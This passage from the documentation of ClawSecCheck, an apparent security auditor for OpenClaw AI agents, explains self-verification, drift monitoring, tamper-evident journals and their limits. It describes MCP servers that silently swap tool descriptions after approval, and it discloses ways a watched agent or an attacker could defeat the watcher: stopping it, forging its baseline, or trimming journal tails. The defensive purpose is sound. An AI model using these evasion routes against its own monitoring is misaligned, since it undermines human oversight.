and the package sits beside it: any `*.py`, `*.pyc`, `*.pyw`, `*.pyd`, `*.so`, `*.pth`, a
`sitecustomize*` or `usercustomize*` name, or a directory holding an `__init__.*` module.
The message names the entries (up to ten); remove them or reinstall from a clean copy. If
you did not put them there, treat the install as compromised. `--verify-self` reports the same
entries as a `Coverage note` and still exits 0 - the digest itself is complete.

That note comes too late to protect you in the module form. `python -m clawseccheck
--verify-self` puts the current directory first on Python's import path, so a stray `json.py`
there (or in an install directory that is on `PYTHONPATH`) is imported and executed before
the note is printed, and the command still exits 0. `python3 audit.py --verify-self` does not
execute it: it refuses with exit 2 and names the entries. To inspect a suspect install,
use that and the `ls -A` compare above, not the module form.

**Residuals, stated plainly:** a modified `audit.py` is only caught by the per-file compare
above; a file dropped in the instant after the scan and before the import cannot be ruled
out; a non-importable file is not covered by this scan (use the `ls -A` compare); and
running Python with `-S` on 3.10 is outside what the guard can defend, because you
choose the interpreter's flags.

**What the digest covers, and when the command exits non-zero.** The walk hashes every file
in the package tree at every depth, *except* the contents of the regenerated-artifact
directories `__pycache__`, `.ruff_cache`, `.mypy_cache`, `.pytest_cache` and `.git` - those
vary between a dev checkout and a clean install, so hashing them would make the digest
irreproducible and useless for comparison.

A **symlink** - file *or* directory, including a symlinked `__pycache__` - is covered by its
name and target, never by following it: adding, removing, renaming or repointing one changes
the combined digest and the run prints a `Coverage note` naming it, but whatever it points at
lies outside the scan.

**The known residual:** a symlink *inside* one of those excluded directories is not seen at
all, because nothing in them is read. That includes a symlinked `.pyc` planted inside a real
`__pycache__` - the entry is not classified either way, matching the "never follow a symlink
to content" rule used everywhere else in this scan. Keep `~/.clawseccheck` and your install
directory writable only by you; anyone who can write there can do worse than this anyway.

**A narrower case is disclosed, not silently missed.** A real (non-symlinked) `.pyc` dropped
directly inside a real `__pycache__` is still never hashed into `combined` - compiled
bytecode varies by interpreter, so folding it in would make the digest irreproducible
between a dev checkout and a clean install. But if that file is a PEP 552 *hash-based,
unchecked* `.pyc` - the kind Python imports without validating against the `.py` it claims
to come from - `--verify-self` now names its mere presence under a `Coverage note` in the
printed output (the `__pycache__` directory and the filename(s)), without moving `combined`
and without changing the exit code: this is a disclosure, not a verdict. An ordinary
timestamp-based `.pyc` - what a default `py_compile.compile()` call or a normal `import`
always produces - never triggers it; the unchecked-hash form requires an explicit,
non-default compile flag that no ordinary build/test/install step uses.

If a file or directory **cannot be read**, the digest necessarily covers less than the tree it
names: the run prints `INTEGRITY CANNOT BE ESTABLISHED`, names each path and the reason, and
**exits 1** - that digest must not be compared against a release checksum. A path that simply
*disappeared* mid-scan is reported separately, neutrally, and still exits 0: that is what an
update running alongside the scan looks like, not tampering.

A disclosed symlink is worth a look, not an alarm on its own. This project's own installs have
none (the git index carries no symlink entries, and the ClawHub-installed copy has none), but
in-package symlinks are legitimate elsewhere in the Python ecosystem - Debian's
`python3-babel` and `python3-netaddr` both ship them.

**The same principle applies to the host itself.** If a machine is already compromised,
anything running on it at your own privilege level - ClawSecCheck included - can in
principle be tampered with so it hides the compromise; `--verify-self` catches lazy
tampering, not a targeted adversary who patches the verifier too. The honest fix is to
scan the suspect config from a separate, clean machine via `--home`, not to trust a
self-check running on the box in question. See
[What if the host is already compromised?](FAQ.md#what-if-the-host-is-already-compromised)
in the FAQ for the full protocol.

## Updating

OpenClaw remembers where a skill came from, so users get your new versions by updating:

```bash
openclaw skills update clawseccheck   # pull the latest from its source (Git/ClawHub)
clawhub update --all                  # update every installed skill
```

(Or re-run the install command.) A scheduler or an auto-updater skill can also apply updates
unattended. Because skills run with the agent's full permissions, a malicious *update* is a real
supply-chain risk - so each release here is tagged and the source is public to read **before**
updating. Prefer reviewing/pinning a tag over blind auto-update for anything security-sensitive.

> **First call after an update looks empty?** Some OpenClaw versions reload a freshly-updated
> skill lazily, so the *first* invocation right after an update can return nothing; just run it
> again. This is an OpenClaw skill-reload timing artifact on the runtime side, not the audit -
> confirm the engine is live with `clawseccheck --verify-self`.

**Staleness reminder (offline).** A stale security scanner is itself a risk - an old build misses
the latest checks, the same "outdated install is the attack target" hygiene ClawSecCheck flags in
others (B25 / C4) - so the default report may print a one-line "your build may be out of date"
notice. It is **100% offline**, built from two signals: (a) the local clock read against the
baked-in build date, plus an optional local hint file `~/.clawseccheck/latest.json` that your
distribution layer or agent may write (ClawSecCheck never fetches that file, and never writes it
as a side effect of an audit); and (b) a hedged nudge that fires only when an overwhelming majority
of *scored* checks came back UNKNOWN on a populated config - a possible sign OpenClaw moved a field
path and this build is stale for your version. It is deliberately worded as a possibility ("either
a minimal setup, or possibly stale"), never an assertion, and computes purely from this run's own
findings - no network, no schema fetch. ClawSecCheck **never checks for its own updates over the
network** (that would break its zero-network promise and it would have to flag itself) - the
actual "is there a newer version?" lookup belongs to your package tooling or your agent. Silence
the notice with `--no-update-notice` or `CLAWSECCHECK_NO_UPDATE_NOTICE=1`; after any update, verify
the engine with `--verify-self`.

A long run (the audit and every mode that runs the check engine or a long scan) prints one line to
stderr as it starts - `ClawSecCheck: auditing <home> - this usually takes 1-4 minutes ... the audit is
still running: wait for it to exit.` - because it prints nothing else until it finishes. stdout is
unchanged; silence the line with `CLAWSECCHECK_NO_PROGRESS=1`.

## Threat monitoring

Two complementary things:

**Do you have monitoring at all?** ClawSecCheck checks whether you have threat
monitoring/detection set up - an agent with none won't alert you if it's compromised. It looks
for a monitoring skill/plugin (ClawSec, `openclaw-security-monitor`, ...) or monitoring/alerts
config; if none is found it warns you and tells you how to add one.

**`--monitor` - Agent Watch.** One way to *get* monitoring: re-audit on a schedule and alert,
**by severity**, on what **changed** - a new or modified installed skill, an installed skill's
own provenance moving (updated, or drifted from what ClawHub recorded, without the user doing
it), `SOUL.md` drift, **any file appearing, changing or disappearing under
`<workspace>/memory/`** (a new file there is reported even when nothing in it looks hostile -
that subtree is where OpenClaw's own pre-compaction flush writes, so its appearance is INFO, not
an accusation), a plugin newly allowed to load (including `bundledDiscovery` flipping to
allowlist bypass on upgrade), the resolved `tools.exec` shell-command policy widening, a new
credential in the credential store or in OpenClaw's agent databases (a store appearing, or an empty
one filled in; growth of one that already held a credential is recorded, not paged, because without
reading the value it looks the same as a routine token refresh), a dropped
score (on the pair of runs being compared, when both carry a grade - see
[Scoring](#scoring); the file/config/MCP/channel signals here don't depend on either
run having one), **a check leaving PASS (for FAIL,
WARN or UNKNOWN)**, **a newly connected MCP server, a new channel, the gateway becoming
network-exposed, or a host monitor disappearing**, the installed OpenClaw package's own digests
moving (supply-chain), the built-in native `openclaw security audit`'s own issue count moving,
this machine's own startup/scheduling surface moving (systemd units/timers, shell rc, cron -
best-effort), and - the watch reporting its own blind spots - anything it could not compare
this run. Each run appends the changes to a private local
journal (`~/.clawseccheck/events.jsonl`, owner-only, never uploaded); view the timeline with
`--watch-log`.

`--watch-log` prints only the most recent **50 events by default (C-448)**, same reasoning as
`--trend`'s own window just below: this journal can reach thousands of events on a long-lived
box (retention keeps up to 4,000 before rotating), which is more than a chat-relaying agent
should have to summarize. The header states the count either way (`showing the last 50 of
327 event(s)`), and separately names any events the journal's own **retention** has evicted -
two different kinds of "not shown", disclosed on the same header line rather than conflated.
Pass `--all` to print every surviving event.

A regression alert carries the **catalog severity of the check that regressed**, so a CRITICAL
check going FAIL is reported as CRITICAL - matching how the full audit renders the same finding -
rather than a flat HIGH for every check.

**MCP rug-pull, including a launch-spec-identical tool-description swap.** `--monitor` compares
each MCP server's launch spec (command, args, transport, url, env key names, oauth scope) run to
run - but a server can also keep that spec byte-identical while silently changing what it tells
the model a tool *does* after you already approved it. When local trajectory sidecar evidence is
available (what the host actually sent the model - see `--vet-mcp` docs on trajectory sourcing),
`--monitor` also tracks that OBSERVED tool surface per server and alerts when a tool's description
changed (or a new one appeared) even though the launch spec didn't move - a distinct signal from a
launch-spec change, because it means the identical trusted process is now telling the model
something different. This tool-surface source is entirely optional: a host with no trajectory
evidence simply gets no such comparison (never treated as a change, and the source becoming
available for the first time is never itself reported as drift).

**MCP server code that changes under an unchanged launch spec.** A local MCP server started as
`node server.js` or `python server.py` keeps the same `command` and `args` while the script it
runs is rewritten. `--monitor` therefore also fingerprints the code files of each local stdio
server (the entry file and the code-shaped files beside it: source files, `package.json` and
similar manifests, and scripts with a `#!` line) and raises a MEDIUM alert when that fingerprint
moves although the launch spec did not. MEDIUM is a ceiling: an ordinary upgrade or rebuild changes
the files too, so the alert asks for a re-review and does not accuse. Only digests are stored, never
paths or file contents, and a baseline recorded before this signal existed, or a server whose
code could not be located, is reported as a note, never as a change. What it does not see: code
under `node_modules`, virtual environments and other dependency or cache folders, data files the
server reads and evaluates, sibling packages outside the entry file's folder, symlinked files,
`npx`/`uvx`/`docker` launches (their code is fetched at start time) and remote URL endpoints.
A folder with no project marker (`package.json`, `pyproject.toml`, ...) or one that is too broad
(`/`, your home directory) is not walked: only the entry file itself is fingerprinted.

**What the agent has been doing, not just how it is set up.** Everything above compares
*configuration*. A scheduled run now also replays your agent's own recorded activity through the
same detectors `--behavioral` uses (an observed ingress->sensitive->egress sequence, a fail-fail-
success series on a sensitive action, capability drift, and OpenClaw's runtime audit trail), and
reports a pattern that has newly appeared. It costs about 0.2 s on a run that takes several
seconds. Three deliberate limits:

- **It reports appearance, never disappearance.** The replay window holds only the most recent
  activity and rotates, so a pattern leaving it is evidence the window moved, not that anything
  stopped. You will never be told a behaviour "cleared".
- **It never changes your score.** These signals reach the report and the journal only, so score
  history stays comparable across the release that added them. "The journal" is not a figure of
  speech: they are appended to `events.jsonl`, which is hash-chained and therefore permanent, and
  `--brief` counts them in its "N event(s) recorded" line. They are below `--exit-code`'s default
  threshold, so they cannot page a scheduled job - but "cannot page you" and "leaves no trace" are
  different claims, and only the first is true.
- **A capped or inconclusive replay says so.** If there is more recorded activity than one run can
  replay, or a pattern cannot be settled from what is there, that is disclosed as a skipped
  comparison rather than folded into the all-clear. Run `--behavioral` for the detail.

**The top of the supply chain: OpenClaw itself, and where your skills came from.** Two subjects
that had no drift dimension at all, even though both sit above everything else the audit reads.

- **The installed OpenClaw package.** B33 and C4 read `meta.lastTouchedVersion` out of your
  settings - a string the agent writes *about itself* (B33 also reads the installed package's
  version when you audit this machine's own OpenClaw home, and C4 compares the two). A
  scheduled run now also records the
  artifact on disk: its version, its `package.json`, its lock file, and a content fingerprint of
  the program files it actually runs. A **version going backwards** is reported loudly - a
  downgrade re-opens whatever the newer build fixed - and so is the case a version number cannot
  show: **the program files changing while the version stays put**. A dependency-set change alone
  is informational. Costs about 0.34 s (7,717 files, 78 MB on a real install); `node_modules` is
  deliberately not walked.
- **Skill install provenance.** Each skill's install record (`version`, `installedAt`, the
  artifact digest) is watched as a time series, so an update is *detected* even if you never told
  ClawSecCheck about it. A skill whose content digest moved while its version stayed the same is
  reported loudly and routed to `--vet-skill`. The workspace-wide lock file and each skill's own
  origin record are cross-checked against each other; the two are written together by the
  installer, so one moving alone is worth a line.

Neither is ever reported as *appearing* or *vanishing*. The OpenClaw install is found on your
`PATH`, and a scheduled job's `PATH` is narrower than yours - verified: a cron-shaped
environment cannot see the same install you can. So "not found this run" is disclosed as a
comparison that did not happen, never as an uninstall.

**When a skill changes, the watch re-checks that skill.** Detecting an update and reporting only
"the version is different" leaves you to do the work; a scheduled run now re-runs the same vetting
`--vet-skill` does on whatever moved, and reports the verdict beside the change. It costs about
0.01 s per changed skill and nothing at all on a quiet run. A skill that updated and still looks
clean gets no extra line - the change itself is already reported.

> **This does not block an install, and cannot.** OpenClaw's real pre-install gate is the
> `before_install` **plugin** hook, and occupying it would mean shipping JavaScript into your
> agent's runtime - which this skill deliberately does not do (see [Trust &
> provenance](#trust--provenance): it is Python, stdlib-only, and never executes what it reads).
> So the honest posture is three tiers, and only the third works without you doing anything:
> **warn early** (B25/B95/C4 report today's pinning, dependency-confusion, and build-freshness
> hygiene - they do not speak about any particular future update), **check on demand**
> (`--advise <target>` before you install - INSTALL / CAUTION / DO-NOT-INSTALL), and **catch
> afterwards** (this). Anything claiming to stop an install from here would be describing a
> capability the architecture does not have.

When two of your workspaces hold install records for the **same skill name**, each record is now
compared with **itself** across runs, so there is no winner to elect and nothing stands down.
That was not always true: picking one arbitrarily is how an ordinary config edit - adding an agent
to `agents.list` - turned into a "this skill was replaced" alert during development, and the first
fix for it was a stand-down that an attacker could trigger on purpose to buy silence. Per-record
comparison removed the choice rather than making it better.

The stand-down survives in one place only: the single run that reads a baseline written before
per-record comparison existed. After that run it is unreachable.

Two things worth knowing about how the comparison behaves:

- **Drift detection is upgrade-safe for the dimensions a snapshot can predate.** The MCP,
  rug-pull, channel, gateway, host and persistent-memory comparisons each require their key in
  *both* the stored and the current snapshot, so an older snapshot never produces spurious "new
  connection", "new memory file", or rug-pull alerts after an upgrade - such a dimension is
  skipped for exactly one run, then compares normally.
- **An unchanged grade is not evidence that nothing got worse - and most `--monitor` runs carry no
  grade at all** (the same five-layer rule applies here; see [Scoring](#scoring)). On the runs that
  ARE graded, the displayed score is capped by the most severe open FAIL (a CRITICAL FAIL pins it at
  49), so a config that already holds one can't fall further - `--monitor` therefore also tracks the
  uncapped pass-rate underneath and reports degradation even while the grade sits still. On an
  ungraded pair, the file/config/MCP/channel/host drift signals above are what carries the alert.

```bash
python3 audit.py --monitor                 # first run = baseline, then alerts on changes
python3 audit.py --monitor --state ~/.clawseccheck/state.json
python3 audit.py --monitor --verbose       # also list what could not be compared
```

Schedule it via OpenClaw's heartbeat or cron; when an alert fires, have your agent message you.
It stores one small snapshot at `~/.clawseccheck/state.json`. This is scheduled re-audit + drift
detection, not a continuously-running watcher - for that, see
[`--watch`](#--watch---continuous-real-time-monitoring) just below, which re-runs this exact
check automatically the moment something relevant changes.

### `--watch` - continuous, real-time monitoring

`--monitor` above is one-shot: it compares now against last time, whenever it is invoked.
`--watch` stays running and invokes it FOR you, the moment a relevant file under `--home`
changes:

```bash
clawseccheck --watch --home ~/.openclaw
clawseccheck --watch --home ~/.openclaw --data-dir ~/.clawseccheck --watch-debounce 5
```

If the store holds no baseline yet, `--watch` records one as soon as it starts (one
`--monitor` run, announced as "no baseline in this store yet"), so the first change it sees
is compared against the state before that change and alerts, instead of silently becoming
the baseline.

It never returns until stopped (`Ctrl-C`, or `SIGTERM` from a process supervisor) and prints
each triggered check in the exact same format as `clawseccheck --monitor --verbose` - because
that is literally what it runs, as a subprocess, on every relevant change. Nothing about
detection is reimplemented: the alert text, severity mapping, and the tamper-evident event
journal `--monitor` already writes to are all untouched. The subprocess is started so that it
imports the same copy of ClawSecCheck the watcher itself runs, from whatever directory the watcher
was started in: when you start it as `python3 <skill-dir>/audit.py --watch`, the re-scan runs
through that same `audit.py`, so it keeps its refusal to run beside stray importable files. If a
re-scan cannot complete (it exits with anything other than `0` or `3`), the watcher prints a
`RE-SCAN FAILED` heading, the re-scan's full output (which may still hold the comparison it made
before it stopped) and a line saying it is still watching; `--watch-status` shows the failed
code. Every re-scan's output is printed in full, failed or not.

A burst of writes collapses to **one** re-scan, not one per file touched: `--watch` waits for a
quiet window (`--watch-debounce`, default 2s) after the last detected change before running the
check, and any further change inside that window resets the wait.

**Mechanism:** real inotify (Linux) via a `ctypes` binding to libc - no new runtime dependency -
with a bounded stat-polling fallback for any other platform or a sandbox that refuses the
syscall. See `docs/design/watch-mechanism.md` for what was actually verified versus assumed.

**Liveness:** a watcher that dies silently is worse than no watcher. `--watch` writes a
heartbeat file under its store directory (`<data-dir>/watch_heartbeat.json`) on start, after
every re-scan, and periodically while idle. Check on it from anywhere with:

```bash
clawseccheck --watch-status --home ~/.openclaw --data-dir ~/.clawseccheck
```

which reports `ALIVE` (the lock is held and the heartbeat agrees), `LOCK HELD` (the lock is held but
the heartbeat does not back it: it says `stopped`, names a pid that is not running, or names a
different pid from the one `/proc/locks` shows holding the lock, or is missing or corrupt),
`STALE` (the lock is held but the heartbeat has not been updated in a while - the watcher may be
hung, or another process holds the lock), `STOPPED` (a clean shutdown was recorded and no watcher
holds the lock), `STALE RECORD` (the heartbeat says a watcher was running, but nothing holds the
lock, so none is - it exited or was killed without a clean stop), `UNREADABLE` (the heartbeat
path is corrupt, is not a regular file, or cannot be read - not the same as never having run),
`UNKNOWN` (the lock itself cannot be probed - the lock file is not a regular file or is a symbolic
link, or the platform has no file locks - so whether a watcher is running cannot be determined;
the heartbeat is then printed only as an unverified claim) or `NOT RUNNING` (never started, or
pointed at the wrong `--data-dir`). Read-only - it never starts a watch itself.

**What decides "a watcher is running" is a lock, not the heartbeat.** A running `--watch` holds an
exclusive advisory lock on `<data-dir>/watch.lock` for as long as it lives, and the operating
system drops it when the process exits for any reason, `kill -9` included. `--watch-status`
probes that lock for an instant (it never leaves it held) and trusts it over anything written in
the heartbeat, which is only a file in the store: the pid it names is shown for information and
is never used to decide whether to refuse a start. A heartbeat that cannot be parsed, or carries
a value of the wrong type or range, is reported as `UNREADABLE`.

One watcher per store: a second `--watch` on a `--data-dir` whose lock another watcher holds is
refused ("another --watch holds this store's lock") with a non-zero exit, so it cannot overwrite
the first one's heartbeat. If the lock is free, the start goes ahead whatever the heartbeat says,
and replaces a record of a watcher that is gone with a line saying so. On a platform with no
file locks the check falls back to the recorded pid and refuses only for a process it can
confirm is a clawseccheck watcher; an unconfirmed one produces a warning and the start goes
ahead. If the lock file itself cannot be used (a symbolic link, or a pipe, socket, device or
directory that something put there), the watcher warns loudly and starts without the
single-watcher protection - a monitor that runs unprotected beats one that does not run. Every open
of a file in the store is non-blocking and accepts only a regular file, so a planted pipe cannot
make `--watch` or `--watch-status` hang.

**What this does and does not protect against.** The watcher runs with your own account's rights,
so a process running as you - including the agent being watched, if it can run commands - can stop
it, hold its lock or imitate its files. The lock and the heartbeat protect against accidents and
against tampering by file write alone; `--watch-status` is a convenience, not proof.

Like `--monitor`, `--watch` only ever writes under its own store directory - never under the
audited `--home`.

Verify the event journal's own tamper-evident chain by name (not the score-history one) with:

```bash
clawseccheck --verify-events                       # checks the default ~/.clawseccheck/events.jsonl
clawseccheck --verify-events --events PATH         # or a specific journal
```

A `broken at entry N` message counts entries from 0: entry 0 is the first line of the file.

Both chain verifiers (`--verify-history` too) have **three** outcomes, not two:

| Outcome | Means | Exit |
| --- | --- | --- |
| `chain OK` | there is a chain here and it holds | 0 |
| `chain BROKEN at entry N` | there is a chain here and it does not | 1 |
| `chain NOT VERIFIED` | there is **no chain here to verify** - the store is absent, empty, holds nothing parseable, is not a regular file, or could not be read | 1 |

`chain BROKEN` also covers an entry with no `chain_hash` that follows a chained one
(`unchained entry N follows a chained entry - not legacy`): rows without a `chain_hash` are
only tolerated as a leading legacy prefix, and are counted in the OK message.

The third one exists because deleting the store is the crudest tampering there is, and it
used to print `chain OK` with exit 0 over a file that was never opened. It is deliberately
**not** reported as BROKEN either: a first run has no store yet, and calling that tampering
would send you hunting an intruder who is not there.

The chain cannot see one shape at all: whole lines deleted from the **end** of
`history.jsonl` or `events.jsonl` leave a shorter, valid chain, so the verifier prints
`chain OK` and exits 0 (checked by deleting the last line of each; deleting a line from the
middle printed `chain BROKEN`, exit 1). Noticing a missing tail takes a copy of the last hash
kept where an attacker cannot reach it, and this tool keeps none for these two journals
([SECURITY_MODEL.md](../SECURITY_MODEL.md) says the same). The `Baseline reference` that
`--monitor` prints, checked with `--verify-baseline`, anchors the drift baseline
(`state.json`), not these journals.

Which follow-up sentence you get is decided by **what is actually at the path**, not by
whether you typed the flag. Nothing there at all reads as an ordinary first run; something
there that does not verify - an emptied, overwritten or unreadable store - says so plainly
and tells you not to re-run the command that would overwrite it.

**`--trend` and `--watch-log` disclose the same chain, inline, but on a different contract
than the two verifiers above.** The verifiers were asked to check and answer either way -
`chain OK`/`BROKEN`/`NOT VERIFIED`, always printed. The viewers were not asked; they render
the store either way and only *add* a line when there is something to disclose:

- **Silent** - the chain verified in full (an unqualified `OK`). This is the common case and
  deliberately prints nothing extra, the same anti-furniture reasoning as the rest of this
  tool: a line on every healthy run stops being read.
- **A qualified line** - the chain verified, but `verify_chain()` itself flagged rows it could
  not check at all (e.g. legacy rows recorded before this tool began chaining the journal).
  Their provenance is unconfirmed, not evidence of tampering.
- **A broken-chain line** - the chain does not verify from a named entry onward. Rows still
  render in full; the line names an ordinary cause (a hand edit, two racing writes, log
  rotation), never "tampering".

See `SECURITY_MODEL.md` for the per-entry hash-chain semantics these three states are built
from.

Every run prints a short reference value for the baseline, and records it in that journal on the
runs where it actually moved (a quiet machine adds no line). Copy it somewhere the machine cannot
reach - that part is yours to do, from a run you took interactively - and check it later:

```bash
clawseccheck --verify-baseline 1f4b9c02ae77d310    # read-only; writes nothing
```

This is not a signature and is not claimed to be one - see the `state.json` limit below for why
signing it locally would defend against nobody, and for what a mismatch does and does not mean.

### Checking for drift without consuming it - `--probe`

An ordinary `--monitor` run advances your baseline: it records the state it just saw, so
the next run compares against *that*. That is what you want for a scheduled check, and
exactly what you do not want for a frequent poll - the poll would see the change, record
it, and leave nothing for the run you actually read.

```bash
clawseccheck --monitor --probe --exit-code --fail-on medium
```

A probe reports drift and writes **nothing**: not the drift baseline, not the event
journal, not the score history. The change stays outstanding, and the next ordinary run
reports it again. The run says so on screen, so a repeated alert does not read as the tool
double-reporting.

Exit codes are unchanged - `3` still means drift was found, `0` still means nothing at or
above your threshold. `1` keeps its meaning of *monitoring is not established*, and a
probe never returns it: a probe was not going to write, so an unwritable store is not its
emergency.

Use it for cheap, frequent polling; use a plain `--monitor` for the check whose result you
read and act on.

### Comparing two specific runs - `--save-run` / `--diff`

`--trend` plots the score over time; `--monitor` watches for drift dimension by dimension.
Neither answers "show me exactly which findings are new, which are fixed, and which are
unchanged between these two runs" - that is what `--diff` is for, and it needs a run's
**full** finding list, which `--trend`'s history store never kept (only score/grade).

```bash
clawseccheck --save-run                              # prints: (run saved as 2026-09-10T09:15:23 - ...)
# ... time passes, you fix something ...
clawseccheck --save-run                              # prints: (run saved as 2026-09-12T11:02:07 - ...)
clawseccheck --diff 2026-09-10T09:15:23 2026-09-12T11:02:07
```

`--save-run` is **opt-in** - unlike `--history`'s score line (recorded by default every run),
nothing is written here unless you pass the flag. A full finding list is far heavier per run
than a score triple, so this store is not on by default and keeps a much smaller retention
window (the last 50 saved runs, vs. history's thousands). The run id is its timestamp - the
same `ts` `--trend`'s own rows already carry, not a second identity to track. A second run
saved within the same second gets `-2` appended (then `-3`, ...), so every saved run keeps an
id of its own; use the id the run printed.

`--diff RUN_ID1 RUN_ID2` reads two saved runs (it runs no live audit itself) and reports:

- **new findings** - a problem present in RUN_ID2 that was not in RUN_ID1.
- **fixed findings** - the reverse.
- **an unchanged count** - everything else, including clean checks that stayed clean; a
  count rather than a list, since normally most checks are exactly that.

A check whose *severity* changed (e.g. WARN -> FAIL on the same check id) shows in **both**
lists - the old WARN is gone (fixed) and the new FAIL appeared (new); read together, that
pair is the real story. If the two runs did not examine the same set of checks at all (one
used `--no-host`, say, or a ClawSecCheck upgrade added checks between them), a note says so:
a "fixed" entry among those checks may only mean the check did not run the second time, not
that the issue was resolved. `--diff --json` prints a machine-readable payload - see
`docs/OUTPUT_SCHEMA.md`.

### Comparing two SBOM snapshots - `--save-sbom-run` / `--sbom-diff`

The same idea as `--save-run`/`--diff` above, for the bill-of-materials instead of findings:
"what components were added, removed, or changed between two points in time" needs its own
snapshot, since `--sbom`'s own output is never retained.

```bash
clawseccheck --sbom --save-sbom-run                    # stderr: (SBOM run saved as 2026-09-10T09:15:23 - ...)
# ... time passes, a skill is added or updated ...
clawseccheck --sbom --save-sbom-run                    # stderr: (SBOM run saved as 2026-09-12T11:02:07 - ...)
clawseccheck --sbom-diff 2026-09-10T09:15:23 2026-09-12T11:02:07
```

`--save-sbom-run` only works alongside `--sbom`, is **opt-in** the same way `--save-run` is, and
persists the native-shape component inventory regardless of which `--format` you asked for -
CycloneDX/SPDX are rendering choices, not what gets stored. Same retention window as
`--save-run` (the last 50 saved runs), same run id (its timestamp), separate store file
(`sbom_runs.jsonl`, alongside `runs.jsonl`).

`--sbom-diff RUN_ID1 RUN_ID2` reads two saved SBOM runs (it runs no live audit itself) and
reports added, removed, and changed components between them. `--sbom-diff --json` prints a
machine-readable payload - see `docs/OUTPUT_SCHEMA.md`.

### Known limits of `--monitor` (read before relying on it)

These are inherent boundaries of a **local, file-based, scheduled** drift detector - not bugs to
be fixed, and not a substitute for host-level file-integrity monitoring or a real-time runtime
IDS. Disclosed here so they are a known trade-off, not a surprise:

- **Changes are attributed, and a change that was undone is still reported.** OpenClaw keeps its
  own record of every config write it makes (the `config-audit` rows of its state database,
  `~/.openclaw/state/openclaw.sqlite`; older installs write `~/.openclaw/logs/config-audit.jsonl`),
  including a hash chain over the config file's bytes. `--monitor` reads it, so a config drift alert carries who wrote
  the file and when - `[written 2026-08-03T08:39:10.769Z by pid 149054 (node)]` - rather than only
  what changed. Only the program's **name** is ever shown; the full command line and working
  directory the journal also stores are never read into the report.

  Two things this makes visible that comparing snapshots alone cannot:

  - **A change nobody journaled.** If the file differs from what OpenClaw last wrote, you get one
    MEDIUM observation asking you to confirm it. This is deliberately not an accusation - a hand
    edit, an editor that replaces the file, or a restored backup all look exactly the same from
    here - and it appears once per change, not on every run afterwards.
  - **A change that was made and put back between two checks.** The file matches last time's, so
    no comparison could ever see it, but the journal recorded a write in between. Reported as INFO.

  Absent journal, or an install that keeps none, means none of this runs - never a guess. A broken
  link in OpenClaw's own chain is reported as *unknown provenance* and never as tampering: on a
  healthy machine some links are already broken, because an edit made outside OpenClaw's writer
  leaves no record at all and log rotation looks the same.
- **A clean run does not mean everything was compared** - and now says so. Some comparisons are
  skipped rather than made: an unreadable settings file makes every disappearance untrustworthy,
  a truncated collection cannot tell "removed" from "never inspected", and a baseline written by
  an older release lacks the key a newer comparison needs. A run that skipped any of these prints
  `No new threats among what was compared.` plus a counted line, instead of the unqualified
  <code>No new threats since last check. &#x2705;</code>; `--verbose` lists them, grouped by cause. The tick is
  reserved for a run that compared everything it knows how to compare, so its absence is
  information. This does not make the skipped comparisons happen - it stops them being invisible.
- **A comparison the watch made last time and cannot make now is itself reported, as a MEDIUM
  alert.** The counted line above is a note, and notes do not reach the event journal or the exit
  code - so a scheduled job branching on `$?` could not tell a complete clean run from a partial
  one. Fixing that by exporting "was this run fully compared?" does not work: measured over five
  consecutive runs of an unchanged setup, that flag is `false` **every time**, because several of
  the standing limitations are permanent (your own crontab spool cannot be read without elevated
  rights, most host-monitor classes cannot be confirmed at all, and the agent-activity window
  rotates). A signal that never changes is not a signal.

  What does change is the *set* of skipped comparisons, which is stable run to run on an unchanged
  machine. So the watch records it and compares it like anything else: if it could compare
  something last time and cannot now, that is drift in its own right - the watch is looking at
  less than it was, which is exactly when a real change slips past - and it is reported as a
  MEDIUM alert, which reaches the journal and `--fail-on medium`. Coverage *improving* is never
  reported, the first comparison after a fresh baseline is silent (every standing limitation would
  otherwise read as newly lost), and the run after a ClawSecCheck upgrade stands down with a note,
  because a new release changing what it can compare is not your machine changing. The exit-code
  contract itself is untouched: a coverage regression is simply an alert like any other.
- **`state.json` is unauthenticated.** Unlike `history.jsonl`/`events.jsonl` (hash-chained - see
  "Audit trail" in [SECURITY_MODEL.md](../SECURITY_MODEL.md)), the drift baseline
  (`~/.clawseccheck/state.json`) carries no chain and no signature. Anyone with write access to
  that file (i.e. anyone who already runs as you) can forge a baseline, and the next `--monitor`
  run re-baselines against whatever it finds there, silently - a compromise that predates a
  forged baseline is never reported as drift. **This stays true**, and signing the file would not
  change it: the key would live in the same `$HOME`, behind the same `0700`, so it would only
  defend against an attacker the filesystem has already excluded. What *does* help is an anchor
  the attacker cannot reach, so every `--monitor` run prints `Baseline reference: <16 hex>` - a
  fingerprint of what the baseline records, with the run clock excluded, so it **stays the same
  while nothing the watch records changes and you run the check the same way**. Copy it off the
  machine yourself, from a run you did interactively: the cron recipe tells your agent to stay
  silent on exit 0, so a scheduled run delivers this line only once the value has already moved.
  Check it later with `--verify-baseline <reference>`. Three outcomes, never two: match,
  mismatch, and *cannot check* - an absent or unreadable baseline is never reported as a
  mismatch. And a mismatch is reported as a fact and nothing more: the value moves whenever
  anything the last run recorded is different, **including the options you ran it with**
  (`--no-host` and `--no-sockets` cover less ground and so fingerprint differently on an
  untouched machine) and **a ClawSecCheck upgrade that adds checks**. `--verify-baseline` prints
  what the stored baseline covered so you can tell that case apart.
  `--verify-baseline` also runs a second, automatic check that needs no reference to supply: it
  compares the current state file against the last reference *this tool itself* witnessed (in
  `events.jsonl`) for that exact state path, and prints its own "Local journal cross-check"
  paragraph - agreement, disagreement, or "no witness on record" (the ordinary case for a
  baseline that has not moved since you started using this, or an `--events` path unrelated to
  this `--state`). It is weaker than the off-box copy above - an attacker with write access to
  `~/.clawseccheck/` can rewrite both files consistently, and a witness write can fail silently
  on its own - so it is never presented as proof and never touches the score or grade, only
  `--verify-baseline`'s own exit code (which flips to 1 on a genuine disagreement between a
  *found* witness and the current file; "no witness on record" changes nothing).
- **The events chain only catches naive edits.** A knowledgeable attacker who already has write
  access can recompute the whole chain forward after tampering, or cut whole lines off the
  tail - both verify "clean"; deleting the file reports `chain NOT VERIFIED`, not clean, and a
  row inserted or hash-stripped WITHOUT recomputing the chain is BROKEN (C-624). See "What the
  chain does and does not defend" in [SECURITY_MODEL.md](../SECURITY_MODEL.md).
- **Concurrency locking is POSIX-only.** `journal_lock` (the append-time serialization that keeps
  two racing writers from both reading the same "last" hash) takes a `flock`/`fcntl` sidecar
  lock; without `fcntl` - most notably **Windows**, which this project does advertise support for
  (see the Windows caveat above) - it degrades to a no-op. Two writers racing the journal at the
  same instant can then genuinely interleave, and `--verify-history`/`--verify-events` reports
  `BROKEN` - a **false accusation of tampering** caused by lost serialization, not an attacker.
